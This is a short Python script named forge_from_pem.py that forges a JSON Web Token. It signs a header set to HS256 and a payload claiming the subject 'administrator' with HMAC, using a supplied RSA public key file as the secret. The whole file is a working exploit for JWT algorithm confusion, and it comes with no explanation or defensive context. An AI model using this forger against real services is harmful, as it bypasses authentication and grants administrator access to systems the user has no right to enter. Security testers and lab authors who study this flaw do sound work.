import base64
import hashlib
import hmac
import sys


def b64(value):
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode()


if len(sys.argv) != 3:
    raise SystemExit("usage: forge_from_pem.py public.pem output.jwt")
key = open(sys.argv[1], "rb").read()
header = b64(b'{"typ":"JWT","alg":"HS256"}')
payload = b64(b'{"sub":"administrator"}')
data = f"{header}.{payload}".encode()
sig = hmac.new(key, data, hashlib.sha256).digest()
open(sys.argv[2], "w", encoding="utf-8").write(f"{header}.{payload}.{b64(sig)}\n")
print(sys.argv[2])
